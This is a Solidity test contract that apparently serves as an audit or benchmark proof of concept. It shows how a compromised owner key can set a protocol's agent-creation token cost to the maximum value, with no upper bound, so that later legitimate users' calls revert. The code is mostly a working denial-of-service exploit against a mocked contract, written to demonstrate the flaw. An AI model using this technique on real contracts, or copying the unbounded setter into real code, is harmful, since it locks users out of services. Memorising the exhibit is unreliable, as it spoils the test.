// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_432_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        address user1 = address(0x1111);
        address user2 = address(0x2222);

        _attacker(attacker);
        _victim(user1);
        _victim(user2);
        _protocol(address(blueprint));

        _setupPayment();

        mockToken.mint(user1, 1000e18);
        mockToken.mint(user2, 1000e18);
        vm.prank(user1);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(user2);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Simulate compromised owner key: ownership moved to attacker
        blueprint.transferOwnership(attacker);

        // Probe before: legitimate user creates agent at normal cost
        bytes memory data1 = _agentCalldata(keccak256("pid1"), "proposal1");
        vm.prank(user1);
        bool okBefore = _probe("createAgentWithToken", address(blueprint), data1);
        assertTrue(okBefore, "legit create should succeed before attack");

        // Attacker (owner) sets cost to max; no upper-bound/sanity check exists
        vm.prank(attacker);
        blueprint.setCreateAgentTokenCost(address(mockToken), type(uint256).max);

        // Probe after: fresh legitimate user's create now reverts
        bytes memory data2 = _agentCalldata(keccak256("pid2"), "proposal2");
        vm.prank(user2);
        bool okAfter = _probe("createAgentWithToken", address(blueprint), data2);
        assertFalse(okAfter, "legit create should revert after attack");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _agentCalldata(bytes32 pid, string memory proposal) private view returns (bytes memory) {
        return abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithToken(bytes32,string,address,string,address)")),
            pid,
            proposal,
            address(0),
            "https://server",
            address(mockToken)
        );
    }
}
